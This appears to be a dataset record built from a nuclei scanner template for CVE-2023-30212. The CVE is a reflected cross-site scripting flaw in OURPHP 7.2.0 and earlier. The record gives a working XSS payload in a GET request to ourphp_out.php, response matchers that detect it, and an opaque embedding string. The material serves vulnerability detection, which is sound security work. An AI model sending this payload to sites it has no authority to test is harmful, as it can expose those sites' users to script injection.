# Slot: a069bebad7f35eb2
## Domain
security/nuclei/medium

## Invariant
OURPHP <= 7.2.0 - Cross Site Scripting

## Context
tags: cve2023, cve, xss, ourphp, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2023/CVE-2023-30212.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/client/manage/ourphp_out.php?ourphp_admin=logout&out=</script><script>alert(document.domain)</script>']

## Gate
- word part=body values=["location.href='../..</script><script>alert(document.domain)</script>'"] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
5eoE9hX5+w77Bw/5CgAI+fQS+v8OB//r7g8J9v/QDvn2+gsD/wQGDgT58AXz9vkBBAIFBAIJA/QZ/Pb8+Q/JEggS++/6+/EK+h/+CQHpBfj1AQUEEAEBGBgA/u0e/OsEF/zqf/IK8vYTAPTyDQQE/BTnAfDz+v4HBvcH/A8DAxkDCAYKCAYBDP70D/0C/fTzABzzDwDzBxfu/esFAvn/BAbv9x8I3fkCDv/47wPw/vr+BwAH+vrrEwj6+/8GDvj18f8HAAEFDPUhCQUJ3v4E+PgL9f0M/fAD8g8REugM7ZwBA/kE8/X7/g4YDPTd9wEb8vsF+O/p9Q4IKQsC9wgKC94FF/wLAwfw+v3oB+3++hT6CQf8CQcF9fr49BX3/PUU8gn1HgP7GvcYAQ3tBgAPDv0KAggO+AwRBPbz7/kD+qj9Awzy/xPi7gX+BAQDAhASAgb/AwEzB/4B+A0BBu0FEf/9CP/+Cv7tAvT/AugIBAr2AAjt/AUP++v3/gYREBf7

## Metadata
- source: marked
- severity: medium
